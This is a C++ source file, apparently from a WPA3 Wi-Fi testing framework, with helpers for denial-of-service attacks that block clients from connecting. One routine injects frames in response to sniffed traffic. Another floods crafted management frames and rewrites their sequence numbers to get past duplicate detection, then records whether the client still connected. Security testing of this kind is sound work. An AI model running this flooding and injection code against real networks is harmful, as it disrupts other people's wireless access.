#include "attacks/DoS_hard/no_connect/no_connect_helpers.h"
#include <chrono>
#include <memory>
#include <vector>
#include "attacks/DoS_soft/bl0ck/bl0ck.h"
#include "attacks/components/setup_connections.h"
#include "attacks/components/sniffer_helper.h"
#include "ex_program/hostapd/hostapd_helper.h"
#include "interrupt.h"
#include "logger/error_log.h"
#include "logger/log.h"
#include "logger/log_util.h"
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/radiotap_defs.h"
#include "observer/graph/graph_elements.h"
#include "observer/resource_checker.h"
#include "visual/result_helper.h"
using namespace std;
using namespace chrono;

namespace wpa3_tester::no_connect {
void setup_or_prompt_client(RunStatus &rs, const ActorPtr &client, const ActorPtr &ap) {
	if(client->is(SK::source, "external")) {
		if(ap->is(SK::source, "internal")) {
			log(LogLevel::INFO,
				"Connect external client to AP - ssid='{}' password='{}'",
				hostapd::get_ssid(rs, "ap"),
				hostapd::get_password(rs, "ap"));
		} else {
			log(LogLevel::INFO, "Connect the external client to the AP manually before the attack");
		}
		return;
	}
	if(!client->is_WB()) { throw setup_err("No-connect attacks require an internal, simulation, or external client"); }
	components::setup_STA(rs, "client");
}

static bool wait_for_connection_after_attack(RunStatus &rs, const int timeout_sec) {
	// external WB APs have no local process in ProcessManager
	// fall back to the internal client's wpa_supplicant log
	if(rs.process_manager.process_exists("ap")) {
		return rs.process_manager.wait_for("ap", "AP-STA-CONNECTED", seconds(timeout_sec), false);
	}
	if(rs.process_manager.process_exists("client")) {
		return rs.process_manager.wait_for("client", "CTRL-EVENT-CONNECTED", seconds(timeout_sec), false);
	}
	interruptible_sleep(seconds(timeout_sec));
	return false;
}

void run_attack(RunStatus &rs, const string &filter, const string &log_msg, const InjectFn &inject_fn) {
	const ActorPtr client = rs.get_actor("client");
	const auto &att_cfg = rs.config().at("attack_config");
	const int attack_time = att_cfg.at("attack_time_sec");
	const ActorPtr attacker = rs.get_actor("attacker");
	const ActorPtr ap = rs.get_actor("ap");
	const string mon_iface = attacker.get_mon_iface();
	attacker->set_mon_channel(ap->get_channel());
	auto [fd, sock_addr] = bl0ck_attack::get_unblocking_socket(mon_iface);
	// start_observers + sleep BEFORE setup_STA: wpa_supplicant starts scanning only
	// when the injection loop is already running, eliminating the unprotected first attempt
	rs.start_observers();
	interruptible_sleep(seconds(att_cfg.at("sleep_before_sec")));
	rs.process_manager.write_log_all(ATTACK_START_tag);
	log(LogLevel::INFO, "{} on {}", log_msg, mon_iface);
	setup_or_prompt_client(rs, client, ap);
	const auto result = components::poll_sniffer<bool>(
		nullptr,
		seconds(attack_time),
		[&](const frame_raw_t &frame) -> optional<bool> { return inject_fn(frame, fd, sock_addr); },
		mon_iface,
		filter);
	if(holds_alternative<StopReason>(result) && get<StopReason>(result) == StopReason::Interrupted) {
		throw interrupted_err("no_connect loop");
	}
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	const bool connected_after = wait_for_connection_after_attack(rs, att_cfg.at("sleep_after_sec"));
	rs.save_result({ { "client_connected_after", connected_after } });
	rs.get_actor("client")->disconnect();
	ap->disconnect();
}

int run_flood_attack(RunStatus &rs, const string &log_msg, const FloodFrameFn &make_frame) {
	const ActorPtr client = rs.get_actor("client");
	const auto &att_cfg = rs.config().at("attack_config");
	const int attack_time = att_cfg.at("attack_time_sec");
	const int burst_size = att_cfg.at("burst_size");
	const int interval_ms = att_cfg.at("flood_interval_ms");
	const ActorPtr attacker = rs.get_actor("attacker");
	const ActorPtr ap = rs.get_actor("ap");
	const string mon_iface = attacker.get_mon_iface();
	attacker->set_mon_channel(ap->get_channel());
	auto [fd, sock_addr] = bl0ck_attack::get_unblocking_socket(mon_iface);
	rs.start_observers();
	interruptible_sleep(seconds(att_cfg.at("sleep_before_sec")));
	rs.process_manager.write_log_all(ATTACK_START_tag);
	log(LogLevel::INFO, "{} on {}", log_msg, mon_iface);
	setup_or_prompt_client(rs, client, ap);
	auto bytes = make_frame();
	// Increment seq_ctl per send -> mac80211 duplicate-detection doesn't drop all
	const size_t seq_ctrl_off = radiotap::get_rt_len(bytes) + offsetof(dot11::MgmtHdr, seq_ctl);
	uint16_t seq_num = 0;
	const auto end_time = steady_clock::now() + seconds(attack_time);
	int injections = 0;
	while(steady_clock::now() < end_time) {
		for(int i = 0; i < burst_size; ++i) {
			if(seq_ctrl_off + sizeof(dot11::SeqCtl) <= bytes.size()) {
				const auto sc = static_cast<uint16_t>((seq_num++ % dot11::SEQ_NUM_MOD) << dot11::SEQCTL_SEQ_SHIFT);
				bytes[seq_ctrl_off] = static_cast<uint8_t>(sc);
				bytes[seq_ctrl_off + 1] = static_cast<uint8_t>(sc >> 8);
			}
			sendto(fd,
				bytes.data(),
				bytes.size(),
				MSG_DONTWAIT,
				reinterpret_cast<const sockaddr *>(&sock_addr),
				sizeof(sock_addr));
		}
		injections += burst_size;
		interruptible_sleep(milliseconds(interval_ms));
	}
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	// wait for connection during the sleep window; flood may leave buffered frames so give it the full timeout
	const bool connected_after = wait_for_connection_after_attack(rs, att_cfg.at("sleep_after_sec"));
	rs.save_result({ { "client_connected_after", connected_after } });
	rs.get_actor("client")->disconnect();
	ap->disconnect();
	return injections;
}

void stats_attack(const RunStatus &rs) {
	nlohmann::json result;
	try {
		result = rs.load_result();
	} catch(...) {}
	result["client_connected"] =
		!get_time_logs(rs, "ap", "AP-STA-CONNECTED", visual::helper::get_run_window(rs)).empty();
	rs.save_result(result);
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	observer::resource_checker::create_graph(rs, rs.get_actor("ap").get(SK::source), elements);
}
}
